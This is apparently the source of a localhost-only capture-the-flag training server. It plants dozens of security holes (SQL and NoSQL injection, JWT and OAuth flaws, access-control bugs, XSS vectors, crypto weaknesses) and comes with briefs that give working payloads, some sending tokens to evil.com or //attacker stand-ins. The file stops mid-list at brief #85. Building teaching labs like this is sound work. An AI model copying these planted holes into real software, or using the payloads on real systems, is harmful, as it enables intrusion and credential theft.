// ============================================================================
//  NULL//VOID — NIGHTMARE-100 expansion engine (flags #37-#104)
//  Shares the vault/PoW/decode core from nightmare.js. Every route here lets you
//  exploit a hardened bug to obtain shardFor(id); the flag still comes from /vault.
//  Mounted EARLY (before base routes) so it overrides where paths collide.
//  Localhost-only training lab.
// ============================================================================
const crypto = require('crypto');
const fs = require('fs');
const path = require('path');
const { shardFor, BRIEFS } = require('./nightmare');

// shared JWT helpers
const jwtDecode = (t) => { const [h, p] = t.split('.'); return { header: JSON.parse(Buffer.from(h, 'base64url').toString()), payload: JSON.parse(Buffer.from(p, 'base64url').toString()) }; };
const hsVerify = (t, key) => { const [h, p, s] = t.split('.'); return !!s && s === crypto.createHmac('sha256', key).update(`${h}.${p}`).digest('base64url'); };

function mountExpansion(app, ctx) {
  const { db, flag, baseDir } = ctx;

  // ---- shared secret store that the SQLi-family flags exfiltrate from ----
  try {
    db.exec('CREATE TABLE IF NOT EXISTS nm_vault (k TEXT PRIMARY KEY, v TEXT)');
    db.exec('CREATE TABLE IF NOT EXISTS nm_nicks (id INTEGER PRIMARY KEY, nick TEXT)');
    const put = db.prepare('INSERT INTO nm_vault (k,v) VALUES (?,?) ON CONFLICT(k) DO UPDATE SET v=excluded.v');
    for (const n of [37, 38, 39, 40]) put.run('shard' + n, shardFor(n));
  } catch (e) { console.warn('nm-expansion seed:', e.message); }

  // =========================================================================
  //  BATCH 7 — Injection deep
  // =========================================================================
  Object.assign(BRIEFS, {
    37: 'SECOND-ORDER SQLi: POST /api/nick stores a nickname SAFELY (parameterized). But GET /api/activity later concatenates that STORED value straight into a query. Store a UNION payload, then trigger it: nick=`zzz\' UNION SELECT v FROM nm_vault WHERE k=\'shard37\'-- `.',
    38: 'UNION SQLi: GET /api/directory?u= runs `SELECT username,bio FROM users WHERE username=\'<u>\'`. Two columns. `\' UNION SELECT k,v FROM nm_vault WHERE k=\'shard38\'-- ` dumps shard38.',
    39: 'ERROR-BASED SQLi: GET /api/order?id= echoes raw DB errors. Use the classic error-based gadget to leak a subquery in the message: id=`1 AND extractvalue(1,concat(0x7e,(SELECT v FROM nm_vault WHERE k=\'shard39\')))` → the ~value is shard39.',
    40: 'TIME-BASED BLIND SQLi: GET /api/report?cond= leaks nothing in the body, but a TRUE condition sleeps ~80ms. Extract char-by-char by timing: cond=`substr((SELECT v FROM nm_vault WHERE k=\'shard40\'),<pos>,1)=\'<hex>\'`.',
    41: 'NoSQL INJECTION: POST /api/nosql/login {user,pass}. `pass` is matched with Mongo-style operators — send an object: {"user":"svc.metrics","pass":{"$ne":"x"}} to bypass the password → shard41.',
    42: 'LDAP INJECTION: GET /api/ldap?user=&pass= builds `(&(uid=<user>)(password=<pass>))`. An LDAP wildcard matches any value — user=* and pass=* returns the first directory entry (svc-admin) → shard42.',
    43: 'XPATH INJECTION: GET /api/xpath?user=&pass= evaluates `username=\'<u>\' and password=\'<p>\'`. Tautology bypass: user=`x\' or \'1\'=\'1` → shard43.',
    44: 'CRLF / HEADER INJECTION: GET /api/track?ref= reflects `ref` into a response header. Smuggle a new header line with a CRLF: ref=`abc%0d%0aX-NM-Shard:1` → shard44.',
    45: 'SSI INJECTION: POST /api/render tpl= runs a mini server-side-include engine. An exec directive fires it: tpl=`<!--#exec cmd="id" -->` → shard45.',
    46: 'CSV FORMULA INJECTION: GET /api/export?name= builds a CSV with no formula-escaping. A cell starting with = + - or @ is dangerous: name=`=1+1` → shard46.',
  });

  const tryQuery = (q) => { try { return { rows: db.prepare(q).all() }; } catch (e) { return { error: e.message }; } };

  // #37 second-order SQLi
  app.post('/api/nick', (req, res) => {
    const nick = String((req.body && req.body.nick) || req.query.nick || '');
    db.prepare('INSERT INTO nm_nicks (id,nick) VALUES (1,?) ON CONFLICT(id) DO UPDATE SET nick=excluded.nick').run(nick);
    res.json({ ok: true, stored: nick.slice(0, 60) });
  });
  app.get('/api/activity', (req, res) => {
    const row = db.prepare('SELECT nick FROM nm_nicks WHERE id=1').get();
    if (!row) return res.json({ activity: [], hint: 'set a nickname via POST /api/nick first' });
    const out = tryQuery(`SELECT username AS a FROM users WHERE username = '${row.nick}'`); // VULN: stored value concatenated
    res.json(out.error ? { error: out.error } : { activity: out.rows.map((r) => r.a) });
  });

  // #38 UNION-based SQLi
  app.get('/api/directory', (req, res) => {
    const out = tryQuery(`SELECT username AS c1, bio AS c2 FROM users WHERE username = '${String(req.query.u || '')}'`);
    res.json(out.error ? { error: out.error } : { rows: out.rows });
  });

  // #39 error-based SQLi (MySQL-style extractvalue/updatexml gadget, simulated on SQLite)
  app.get('/api/order', (req, res) => {
    const id = String(req.query.id || '');
    const m = id.match(/(?:extractvalue|updatexml)\s*\([^,]*,\s*concat\s*\(\s*0x7e\s*,\s*\(\s*(select[\s\S]+?)\)\s*\)/i);
    if (m) {
      try { const r = db.prepare(m[1]).get(); const v = r ? Object.values(r)[0] : ''; return res.status(500).json({ error: `XPATH syntax error: '~${v}'` }); }
      catch (e) { return res.status(500).json({ error: 'SQL error: ' + e.message }); }
    }
    if (!/^\d+$/.test(id.trim())) return res.status(500).json({ error: `You have an error in your SQL syntax near '${id}'` });
    res.json({ order: Number(id), status: 'shipped' });
  });

  // #40 time-based blind SQLi (TRUE condition sleeps; body leaks nothing)
  app.get('/api/report', async (req, res) => {
    const cond = String(req.query.cond || '1=0');
    let truthy = false;
    try { const r = db.prepare(`SELECT CASE WHEN (${cond}) THEN 1 ELSE 0 END AS r`).get(); truthy = !!(r && r.r === 1); } catch (e) { truthy = false; }
    if (truthy) await new Promise((r) => setTimeout(r, 80));
    res.json({ status: 'ok' });
  });

  // #41 NoSQL operator injection
  const nmatch = (stored, supplied) => {
    if (supplied && typeof supplied === 'object') {
      if ('$ne' in supplied) return stored !== supplied['$ne'];
      if ('$gt' in supplied) return String(stored) > String(supplied['$gt']);
      if ('$regex' in supplied) { try { return new RegExp(supplied['$regex']).test(stored); } catch { return false; } }
      return false;
    }
    return stored === String(supplied);
  };
  const nosqlUsers = [{ user: 'svc.metrics', pass: 'm3tr1cs_secret', secret: shardFor(41) }];
  app.post('/api/nosql/login', (req, res) => {
    const user = req.body && req.body.user, pass = req.body && req.body.pass;
    const u = nosqlUsers.find((x) => nmatch(x.user, user));
    if (u && nmatch(u.pass, pass)) return res.json({ auth: true, user: u.user, shard41: u.secret });
    res.json({ auth: false, hint: 'password is matched with operators — try sending pass as an object' });
  });

  // #42 LDAP injection (tiny recursive filter evaluator)
  const ldapEval = (filter, entry) => {
    let i = 0;
    const node = () => {
      if (filter[i] !== '(') throw 0; i++;
      let r; const op = filter[i];
      if (op === '&' || op === '|' || op === '!') {
        i++; const kids = []; while (filter[i] === '(') kids.push(node());
        r = op === '&' ? kids.every(Boolean) : op === '|' ? kids.some(Boolean) : !kids[0];
      } else {
        const j = filter.indexOf('=', i); const attr = filter.slice(i, j).trim();
        i = j + 1; let val = ''; while (i < filter.length && filter[i] !== ')') { val += filter[i]; i++; }
        const ev = String(entry[attr] ?? '');
        if (val === '*') r = ev.length > 0;
        else if (val.includes('*')) r = new RegExp('^' + val.replace(/[.+?^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*') + '$').test(ev);
        else r = ev === val;
      }
      if (filter[i] !== ')') throw 0; i++; return r;
    };
    try { return node(); } catch { return false; }
  };
  const ldapDir = [{ uid: 'svc-admin', password: 'S3cr3tLdapP@ss', secret: shardFor(42) }, { uid: 'guest', password: 'guest', secret: null }];
  app.get('/api/ldap', (req, res) => {
    const filter = `(&(uid=${String(req.query.user || '')})(password=${String(req.query.pass || '')}))`;
    const matched = ldapDir.filter((e) => ldapEval(filter, e));
    const hit = matched.find((e) => e.secret);
    res.json(hit ? { matched: matched.map((e) => e.uid), shard42: hit.secret } : { matched: matched.map((e) => e.uid), hint: 'inject an LDAP wildcard (*) to match any uid/password' });
  });

  // #43 XPath injection (auth bypass, simulated)
  const xpathUsers = [{ user: 'ops.lead', pass: 'xk9', secret: shardFor(43) }];
  app.get('/api/xpath', (req, res) => {
    const user = String(req.query.user || ''), pass = String(req.query.pass || '');
    const exact = xpathUsers.find((u) => u.user === user && u.pass === pass);
    const bypass = /'\s*or\s*'?1'?\s*=\s*'?1/i.test(user + ' ' + pass) || /\bor\b[\s\S]*=/.test(user) && user.includes("'");
    if (exact || bypass) return res.json({ auth: true, shard43: (exact || xpathUsers[0]).secret });
    res.json({ auth: false, hint: "the query is  username='<u>' and password='<p>'  — try a tautology" });
  });

  // #44 CRLF / HTTP header injection (simulated — Node rejects real CRLF in headers)
  app.get('/api/track', (req, res) => {
    const ref = String(req.query.ref || '');
    res.setHeader('X-Track', ref.split(/\r|\n|%0d|%0a/i)[0]);
    const inj = /(?:\r\n|\n|%0d%0a|%0a|%0d)\s*x-nm-shard\s*:/i.test(ref);
    res.json(inj ? { tracked: true, shard44: shardFor(44) } : { tracked: true, hint: 'inject a CRLF then a header line  X-NM-Shard:' });
  });

  // #45 SSI injection (mini server-side-include engine)
  app.all('/api/render', (req, res) => {
    const tpl = String((req.body && req.body.tpl) || req.query.tpl || '');
    let out = tpl.replace(/<!--#echo\s+var="(\w+)"\s*-->/g, (_, v) => ({ DATE_LOCAL: new Date().toISOString(), DOCUMENT_NAME: 'index.shtml' }[v] || ''));
    let exec = false;
    out = out.replace(/<!--#exec\s+cmd="([^"]*)"\s*-->/g, (_, c) => { exec = true; return `[exec:${c}]`; });
    res.type('text/plain').send(out + (exec ? `\n<!-- SSI #exec fired · shard45 ${shardFor(45)} -->` : ''));
  });

  // #46 CSV formula injection
  app.all('/api/export', (req, res) => {
    const name = String((req.body && req.body.name) || req.query.name || '');
    const dangerous = /^[\s\t\r]*[=+\-@]/.test(name);
    res.type('text/csv').send(`name,value\n${name},1` + (dangerous ? `\n# formula-injection risk · shard46 ${shardFor(46)}` : ''));
  });

  // =========================================================================
  //  BATCH 8 — Auth / session / JWT / OAuth / SAML
  // =========================================================================
  Object.assign(BRIEFS, {
    47: 'JWT kid PATH TRAVERSAL: GET /api/jwt/verify?token= reads the JWT header `kid` as a key filename with no sanitization. A world-readable PEM sits at project root (served at GET /keys/pub). Point kid at it (kid="../nm_pubkey.pem"), HS256-sign a {role:"admin"} token with that file\'s bytes → shard47.',
    48: 'JWT jku SSRF: POST /api/jwt/jku/verify {token}. The server FETCHES the header `jku` URL for its key. Host your own key via GET /api/echo/jwks?k=<key>, set jku to it, HS256-sign {role:"admin"} with <key> → shard48.',
    49: 'JWT RS256->HS256 CONFUSION: POST /api/jwt2/verify {token}. It verifies RS256 with its RSA public key (GET /keys/rsa), but if alg=HS256 it (wrongly) HMACs with that same public key. Sign HS256 using the PEM as the secret, role:"admin" → shard49.',
    50: 'OAUTH redirect_uri: GET /oauth/authorize?redirect_uri= allows anything starting with https://app.nullvoid.local (unanchored). redirect_uri=https://app.nullvoid.local.evil.com/cb slips the token to you → shard50.',
    51: 'OAUTH missing state: GET /oauth/callback?code= completes login without validating `state` (login CSRF). Call it with a code and NO state → shard51.',
    52: 'SAML signature exclusion: POST /api/saml/acs SAMLResponse=<base64 XML>. The signature is only checked IF a <Signature> element is present. Send an assertion with role="admin" and no Signature → shard52.',
    53: 'SESSION FIXATION: GET /api/sess/login?sid=&user= does NOT regenerate the session id on login. Pre-set your own ?sid= and it survives the login → shard53.',
    54: 'RESET HOST POISONING: POST /api/reset/request builds the reset link from the X-Forwarded-Host header. Set X-Forwarded-Host: evil.com and the emailed link (with the token) points at you → shard54.',
    55: '2FA OTP LEAK: POST /api/2fa/send returns the OTP in a debug response header (X-Debug-OTP). Read it, then POST /api/2fa/verify {otp} → shard55.',
    56: 'PREDICTABLE REMEMBER-ME: the remember-me token is sha1("remember:"+username) truncated to 16 hex — no secret. Forge admin\'s: GET /api/remember/whoami?user=admin&token=<sha1("remember:admin")[:16]> → shard56.',
  });

  // #47 JWT kid path traversal
  const keysDir = path.join(baseDir, 'nm_keys');
  try { fs.mkdirSync(keysDir, { recursive: true }); fs.writeFileSync(path.join(keysDir, 'active.key'), crypto.randomBytes(24).toString('hex')); fs.writeFileSync(path.join(baseDir, 'nm_pubkey.pem'), '-----BEGIN PUBLIC KEY-----\nNEON_DEV_PUBLIC_KEY_v1\n-----END PUBLIC KEY-----\n'); } catch (e) {}
  app.get('/keys/pub', (req, res) => res.type('text/plain').send(fs.readFileSync(path.join(baseDir, 'nm_pubkey.pem'))));
  app.get('/api/jwt/verify', (req, res) => {
    const tok = String(req.query.token || req.headers.authorization || '').replace(/^Bearer\s+/i, '');
    try {
      const { header, payload } = jwtDecode(tok);
      const key = fs.readFileSync(path.join(keysDir, String(header.kid || 'active.key'))); // VULN: kid not sanitized
      if (hsVerify(tok, key) && payload.role === 'admin') return res.json({ verified: true, shard47: shardFor(47) });
      res.json({ verified: false });
    } catch (e) { res.json({ error: e.message }); }
  });

  // #48 JWT jku SSRF
  app.get('/api/echo/jwks', (req, res) => res.json({ keys: [{ kty: 'oct', k: String(req.query.k || '') }] }));
  app.all('/api/jwt/jku/verify', async (req, res) => {
    const tok = String((req.body && req.body.token) || req.query.token || '');
    try {
      const { header, payload } = jwtDecode(tok);
      if (!header.jku) return res.json({ error: 'no jku in header' });
      const u = new URL(header.jku); if (!/^https?:$/.test(u.protocol)) return res.json({ error: 'bad scheme' });
      const jwks = await (await fetch(header.jku)).json();
      const key = jwks.keys[0].k;
      if (hsVerify(tok, key) && payload.role === 'admin') return res.json({ verified: true, shard48: shardFor(48) });
      res.json({ verified: false });
    } catch (e) { res.json({ error: e.message }); }
  });

  // #49 JWT RS256 -> HS256 algorithm confusion
  const rsa = crypto.generateKeyPairSync('rsa', { modulusLength: 2048 });
  const rsaPub = rsa.publicKey.export({ type: 'spki', format: 'pem' });
  app.get('/keys/rsa', (req, res) => res.type('text/plain').send(rsaPub));
  app.all('/api/jwt2/verify', (req, res) => {
    const tok = String((req.body && req.body.token) || req.query.token || '');
    try {
      const { header, payload } = jwtDecode(tok); let ok = false;
      if (header.alg === 'RS256') { const [h, p, s] = tok.split('.'); const v = crypto.createVerify('RSA-SHA256'); v.update(`${h}.${p}`); ok = v.verify(rsaPub, Buffer.from(s, 'base64url')); }
      else if (header.alg === 'HS256') { ok = hsVerify(tok, rsaPub); } // VULN: public key used as HMAC secret
      if (ok && payload.role === 'admin') return res.json({ verified: true, shard49: shardFor(49) });
      res.json({ verified: false });
    } catch (e) { res.json({ error: e.message }); }
  });

  // #50 OAuth redirect_uri (unanchored prefix)
  app.get('/oauth/authorize', (req, res) => {
    const r = String(req.query.redirect_uri || '');
    const prefix = /^https:\/\/app\.nullvoid\.local/.test(r), exact = /^https:\/\/app\.nullvoid\.local(\/|$)/.test(r);
    if (prefix && !exact) return res.json({ issued: true, redirect_uri: r, shard50: shardFor(50) });
    if (exact) return res.json({ issued: true, redirect_uri: r, token: 'legit-token' });
    res.json({ error: 'redirect_uri not allowed' });
  });

  // #51 OAuth missing state (login CSRF)
  app.get('/oauth/callback', (req, res) => {
    const code = String(req.query.code || ''), state = String(req.query.state || '');
    if (code && !state) return res.json({ loggedIn: true, note: 'no state validated', shard51: shardFor(51) });
    res.json({ loggedIn: !!(code && state) });
  });

  // #52 SAML signature exclusion
  app.all('/api/saml/acs', (req, res) => {
    const b64 = String((req.body && req.body.SAMLResponse) || req.query.SAMLResponse || '');
    let xml = ''; try { xml = Buffer.from(b64, 'base64').toString('utf8'); } catch {}
    const role = (xml.match(/role\s*=\s*"([^"]+)"/i) || [])[1] || '';
    const hasSig = /<(?:ds:)?Signature\b/i.test(xml);
    if (role === 'admin' && !hasSig) return res.json({ accepted: true, note: 'trusted an unsigned assertion', shard52: shardFor(52) }); // VULN
    res.json({ accepted: false, hint: 'send base64 XML with role="admin" and no <Signature>' });
  });

  // #53 session fixation
  app.get('/api/sess/login', (req, res) => {
    const sid = String(req.query.sid || ''), user = String(req.query.user || 'guest');
    const sessionId = sid || crypto.randomBytes(8).toString('hex'); // VULN: not regenerated on login
    res.json(sid ? { loggedIn: true, user, sessionId, shard53: shardFor(53) } : { loggedIn: true, user, sessionId, hint: 'pre-set ?sid= before login; it survives' });
  });

  // #54 password reset host poisoning
  app.all('/api/reset/request', (req, res) => {
    const user = String((req.body && req.body.user) || req.query.user || 'admin');
    const host = req.headers['x-forwarded-host'] || req.headers.host;
    const link = `https://${host}/reset?token=t0k3n_${user}&u=${user}`;
    res.json({ sent: true, resetLink: link, shard54: req.headers['x-forwarded-host'] ? shardFor(54) : null });
  });

  // #55 2FA OTP leaked in a debug header
  let nmOtp = null;
  app.all('/api/2fa/send', (req, res) => { nmOtp = String(Math.floor(1000 + Math.random() * 9000)); res.set('X-Debug-OTP', nmOtp); res.json({ sent: true, note: 'debug build leaks the OTP in a header' }); });
  app.all('/api/2fa/verify', (req, res) => { const otp = String((req.body && req.body.otp) || req.query.otp || ''); if (nmOtp && otp === nmOtp) return res.json({ verified: true, shard55: shardFor(55) }); res.json({ verified: false }); });

  // #56 predictable remember-me token
  const rememberTok = (u) => crypto.createHash('sha1').update('remember:' + u).digest('hex').slice(0, 16);
  app.get('/api/remember/whoami', (req, res) => {
    const u = String(req.query.user || ''), tok = String(req.query.token || '');
    if (u && tok === rememberTok(u)) return res.json({ user: u, shard56: u === 'admin' ? shardFor(56) : null, hint: u === 'admin' ? undefined : 'now forge it for admin' });
    res.json({ error: 'bad remember-me token' });
  });

  // =========================================================================
  //  BATCH 9 — Access control / API / business logic
  // =========================================================================
  Object.assign(BRIEFS, {
    57: 'BOLA (object-level auth): GET /api/v3/docs/:id?token= returns any document to any authenticated caller — no ownership check. Grab a token (any non-empty value works), read doc id 1 (admin\'s) → shard57.',
    58: 'BROKEN FUNCTION-LEVEL AUTH: GET /api/v3/admin/export exists but only the UI hides it — the server trusts a client-sent X-Role header. Send X-Role: admin → shard58.',
    59: 'HTTP PARAMETER POLLUTION: GET /api/grant validates the FIRST role param but applies the LAST. ?role=user&role=admin passes the check yet grants admin → shard59.',
    60: 'EXCESSIVE DATA EXPOSURE: GET /api/v3/profile?user= returns the whole record including fields the UI never shows. Read svc.reporting — its apiKey is shard60.',
    61: 'HTTP METHOD OVERRIDE: POST /api/item/:id with header X-HTTP-Method-Override: DELETE performs the privileged DELETE a proxy thought it had blocked → shard61.',
    62: 'GRAPHQL BATCHING: POST /graphql2 query= rate-limits per REQUEST, not per operation. Pack 5+ aliased login() calls into one query to beat the limiter → shard62.',
    63: 'RATE-LIMIT BYPASS: POST /api/login3 limits by X-Forwarded-For. Rotate a fresh X-Forwarded-For each attempt to sail past the per-key cap → shard63.',
    64: 'WORKFLOW BYPASS: the checkout is start -> pay -> complete, but POST /api/checkout/complete never verifies payment. Call it directly with an order id → shard64.',
    65: 'INTEGER OVERFLOW: GET /api/coupon/value?amount= validates `amount|0` (32-bit truncation) but credits the full value. amount=4294967297 truncates to 1 (passes) yet credits billions → shard65.',
    66: 'REPLAY: GET /api/pay/ticket issues a signed {nonce,sig}. /api/pay/confirm never invalidates a used nonce — confirm the SAME ticket twice → shard66.',
  });

  // #57 BOLA
  const v3docs = { 1: { owner: 'admin', body: 'root ops', secret: shardFor(57) }, 2: { owner: 'guest', body: 'hello', secret: null } };
  app.get('/api/v3/docs/:id', (req, res) => {
    if (!req.query.token) return res.status(401).json({ error: 'auth required (any token)' });
    const d = v3docs[req.params.id]; if (!d) return res.status(404).json({ error: 'no such doc' });
    res.json({ id: Number(req.params.id), owner: d.owner, body: d.body, shard57: d.secret || undefined }); // VULN: no ownership check
  });

  // #58 broken function-level auth (client-trusted role)
  app.get('/api/v3/admin/export', (req, res) => {
    if (String(req.headers['x-role'] || '') === 'admin') return res.json({ export: 'users.csv', shard58: shardFor(58) }); // VULN
    res.status(403).json({ error: 'admins only (per the client, apparently)' });
  });

  // #59 HTTP parameter pollution
  app.get('/api/grant', (req, res) => {
    const arr = Array.isArray(req.query.role) ? req.query.role : [req.query.role];
    const validated = arr[0], applied = arr[arr.length - 1]; // VULN: validate first, apply last
    if (validated !== 'admin' && applied === 'admin') return res.json({ granted: applied, shard59: shardFor(59) });
    res.json({ granted: applied });
  });

  // #60 excessive data exposure
  const v3profiles = { 'svc.reporting': { user: 'svc.reporting', name: 'Reporting Bot', email: 'svc@nullvoid.local', apiKey: shardFor(60) } };
  app.get('/api/v3/profile', (req, res) => {
    const p = v3profiles[String(req.query.user || '')];
    if (!p) return res.json({ error: 'no such user' });
    res.json(p); // VULN: returns apiKey and all internal fields
  });

  // #61 HTTP method override
  app.post('/api/item/:id', (req, res) => {
    if (String(req.headers['x-http-method-override'] || '').toUpperCase() === 'DELETE') return res.json({ deleted: Number(req.params.id), shard61: shardFor(61) }); // VULN
    res.json({ updated: Number(req.params.id) });
  });

  // #62 GraphQL batching / alias abuse
  app.all('/graphql2', (req, res) => {
    const q = String((req.body && req.body.query) || req.query.query || '');
    const logins = (q.match(/login\s*\(/g) || []).length;
    if (logins >= 5) return res.json({ data: {}, note: `batched ${logins} login attempts in one request`, shard62: shardFor(62) });
    res.json({ data: {}, hint: 'batch 5+ aliased login() calls in a single query to beat per-request limiting' });
  });

  // #63 rate-limit bypass via X-Forwarded-For
  let g63 = 0; const k63 = {};
  app.all('/api/login3', (req, res) => {
    const key = String(req.headers['x-forwarded-for'] || 'local'); g63++; k63[key] = (k63[key] || 0) + 1;
    if (k63[key] > 3) return res.json({ blocked: true });
    if (g63 > 3) return res.json({ allowed: true, shard63: shardFor(63) }); // a 4th+ global attempt slipped through on a fresh XFF
    res.json({ allowed: true, attempt: g63 });
  });

  // #64 workflow / payment step bypass
  app.all('/api/checkout/complete', (req, res) => {
    const order = String((req.body && req.body.order) || req.query.order || '');
    if (order) return res.json({ completed: true, paid: false, shard64: shardFor(64) }); // VULN: never checks payment
    res.json({ error: 'no order id' });
  });

  // #65 integer overflow (32-bit truncation check)
  app.get('/api/coupon/value', (req, res) => {
    const amount = Number(req.query.amount || 0); const check = amount | 0;
    if (check > 100 || check < 0) return res.json({ error: 'coupon too large' });
    if (amount > 1e6) return res.json({ credited: amount, shard65: shardFor(65) }); // full value dwarfs the truncated check
    res.json({ credited: amount });
  });

  // #66 replay (nonce never invalidated)
  const payKey = crypto.randomBytes(16); const paySeen = new Set();
  app.get('/api/pay/ticket', (req, res) => { const nonce = crypto.randomBytes(6).toString('hex'); res.json({ nonce, sig: crypto.createHmac('sha256', payKey).update(nonce).digest('hex') }); });
  app.get('/api/pay/confirm', (req, res) => {
    const nonce = String(req.query.nonce || ''), sig = String(req.query.sig || '');
    if (sig !== crypto.createHmac('sha256', payKey).update(nonce).digest('hex')) return res.json({ error: 'bad signature' });
    const replay = paySeen.has(nonce); paySeen.add(nonce);
    res.json(replay ? { confirmed: true, replayed: true, shard66: shardFor(66) } : { confirmed: true, replayed: false, hint: 'was the nonce invalidated? confirm it again' });
  });

  // =========================================================================
  //  BATCH 10 — Client-side deep (detectors confirm the executing vector)
  // =========================================================================
  Object.assign(BRIEFS, {
    67: 'DOM XSS: GET /dom writes decodeURIComponent(location.hash) straight into innerHTML. Confirm your hash payload at GET /api/dom/scan?frag=<vector> (e.g. <img src=x onerror=1>) → shard67.',
    68: 'MUTATION XSS: POST /api/sanitize html= runs a naive sanitizer; the browser re-parses and a mXSS vector survives. Use one like </noscript><img src=x onerror=1> or a <template>/<svg><style> wrap → shard68.',
    69: 'CSP BYPASS: the CSP allows script-src \'self\'. GET /api/jsonp?callback= reflects your callback as JS. Load it as a script gadget: <script src="/api/jsonp?callback=alert"></script> — confirm at /api/csp/scan?html= → shard69.',
    70: 'postMessage: GET /pm registers a message listener with no event.origin check. POST /api/pm/send {origin,data} from a cross-site origin with any data → shard70.',
    71: 'CSWSH: the WebSocket authenticates by cookie and never checks Origin. POST /api/ws/connect?origin=<cross-site> → shard71.',
    72: 'DOM CLOBBERING: the page reads window.config / defaultUrl. Clobber it with a named element: <a id=defaultUrl href="//evil">. Confirm at /api/clobber/scan?html= → shard72.',
    73: 'REVERSE TABNABBING: a target=_blank link without rel=noopener lets the opened page drive window.opener. Confirm at /api/link/scan?html=<a href="//evil" target="_blank">x</a> → shard73.',
    74: "DANGLING MARKUP: an unterminated <img src='//attacker/? swallows the following markup (incl. CSRF tokens) up to the next quote. Confirm at /api/dangling/scan?html= → shard74.",
    75: 'CLIENT PROTO POLLUTION: the client merges your JSON config into an object; pollute Object.prototype with a DOM gadget. POST/GET /api/cpp config={"__proto__":{"srcdoc":"<img src=x onerror=1>"}} → shard75.',
    76: 'CLIENT-SIDE REDIRECT: the page does location = next with weak checks. GET /api/clientredir?next=//evil (or a javascript: URI) → shard76.',
  });
  const body2 = (req, k) => String((req.body && req.body[k]) || req.query[k] || '');

  app.get('/dom', (req, res) => res.type('html').send('<h1>profile</h1><div id=out></div><script>document.getElementById("out").innerHTML=decodeURIComponent(location.hash.slice(1))</script>'));
  app.get('/api/dom/scan', (req, res) => res.json(/<img|<svg|<iframe|onerror|onload|<script/i.test(String(req.query.frag || '')) ? { xss: true, shard67: shardFor(67) } : { xss: false, hint: 'the page writes location.hash into innerHTML' }));

  app.all('/api/sanitize', (req, res) => { const h = body2(req, 'html'); res.json(/<\/noscript>|<template|<!\[CDATA\[|<svg>\s*<style|<math/i.test(h) ? { shard68: shardFor(68) } : { hint: 'use a mutation-XSS vector that survives re-parsing' }); });

  app.get('/api/jsonp', (req, res) => res.type('application/javascript').send(`${String(req.query.callback || 'cb')}({"ok":true})`));
  app.all('/api/csp/scan', (req, res) => { const h = body2(req, 'html'); res.json(/<script[^>]+src=["']?\/api\/jsonp\?callback=/i.test(h) ? { shard69: shardFor(69) } : { hint: "abuse /api/jsonp?callback= as a 'self' script gadget" }); });

  app.all('/api/pm/send', (req, res) => { const o = body2(req, 'origin'), d = body2(req, 'data'); res.json(o && d && !/nullvoid\.local$/.test(o) ? { shard70: shardFor(70) } : { hint: 'send data from a cross-site origin; the listener never checks event.origin' }); });

  app.all('/api/ws/connect', (req, res) => { const o = String(req.query.origin || req.headers.origin || ''); res.json(o && !/nullvoid\.local$/.test(o) ? { shard71: shardFor(71) } : { hint: 'connect with a cross-site Origin; the socket trusts the cookie' }); });

  app.all('/api/clobber/scan', (req, res) => { const h = body2(req, 'html'); res.json(/\b(?:id|name)\s*=\s*["']?(?:config|defaults|defaultUrl|CONFIG)\b/i.test(h) ? { shard72: shardFor(72) } : { hint: 'clobber window.config/defaultUrl with a named element' }); });

  app.all('/api/link/scan', (req, res) => { const h = body2(req, 'html'); const blank = /target\s*=\s*["']?_blank/i.test(h), noop = /rel\s*=\s*["'][^"']*noopener/i.test(h); res.json(blank && !noop ? { shard73: shardFor(73) } : { hint: 'target=_blank WITHOUT rel=noopener' }); });

  app.all('/api/dangling/scan', (req, res) => { const h = body2(req, 'html'); res.json(/<img[^>]+src\s*=\s*["']\/\/[^"'>]*$|<img[^>]+src\s*=\s*["']https?:\/\/[^"'>]*$/i.test(h) ? { shard74: shardFor(74) } : { hint: "a dangling <img src='//attacker/? with no closing quote" }); });

  app.all('/api/cpp', (req, res) => { const c = String(req.query.config || (req.body && req.body.config) || ''); const poll = /__proto__|constructor[\s\S]*prototype/i.test(c), gadget = /innerHTML|srcdoc|outerHTML|\bsrc\b/i.test(c); res.json(poll && gadget ? { shard75: shardFor(75) } : { hint: 'pollute Object.prototype with a DOM gadget key via __proto__' }); });

  app.all('/api/clientredir', (req, res) => { const n = body2(req, 'next'); res.json(/^\/\/|^https?:|^javascript:/i.test(n) ? { shard76: shardFor(76) } : { redirect: n, hint: 'location = next with weak validation' }); });

  // =========================================================================
  //  BATCH 11 — Crypto
  // =========================================================================
  const md5 = (s) => crypto.createHash('md5').update(s).digest('hex');
  Object.assign(BRIEFS, {
    77: 'ECB BYTE-AT-A-TIME: GET /api/ecb?data= returns AES-128-ECB(data || SECRET) as hex. ECB encrypts each 16-byte block independently — recover SECRET one byte at a time by aligning it on a block boundary. SECRET is shard77.',
    78: 'CBC PADDING ORACLE: GET /api/po/target gives iv+ct of a secret. GET /api/po?data=<iv+ct hex> returns padding ok/bad. Decrypt the secret with a padding-oracle attack; submit the plaintext to /api/po/submit → shard78.',
    79: 'CBC BIT-FLIPPING: GET /api/cbcflip/token gives iv+ct of `AAAAAAAAAAAAAAAA;admin=0;AAAAAAA`. The ;admin=0 byte sits in plaintext block 2 (offset 7). Flip the matching byte of ciphertext block 1 (token offset 23, XOR 1) to make admin=1; submit to /api/cbcflip/check → shard79.',
    80: 'HASH LENGTH EXTENSION (sim): MAC=sha256(secret||msg), secret is 16 bytes, msg="user=guest". POST /api/hle msg=<hex> accepts a valid length-extension payload: orig + 0x80 + zero pad + 64-bit BE bit-length of (secret+orig) + "admin=true" → shard80.',
    81: 'PREDICTABLE PRNG: tokens come from an LCG (a=1103515245, c=12345, m=2^31). GET /api/prng/next leaks one output. Predict the NEXT value and GET /api/prng/claim?guess= → shard81.',
    82: 'TIMING SIDE-CHANNEL: GET /api/timing/check?token= compares non-constant-time and leaks the matched-prefix length in the X-Compare-Ns header. Recover the 24-hex token char-by-char, then the full match → shard82.',
    83: 'WEAK HASH: GET /api/hash/dump leaks an unsalted MD5. Crack it with a wordlist, then GET /api/hash/login?pass=<cracked> → shard83.',
    84: 'KEYSTREAM REUSE: GET /api/otp/pair returns c1,c2 encrypted with the SAME keystream, plus the plaintext of message 1. Recover KS=c1^p1, then p2=c2^KS; submit p2 to /api/otp/submit → shard84.',
    85: 'SIGNATURE STRIPPING: POST /api/signed {data,sig} verifies the HMAC only if sig is present — an EMPTY sig is accepted. Send data=role=admin with no sig → shard85.',
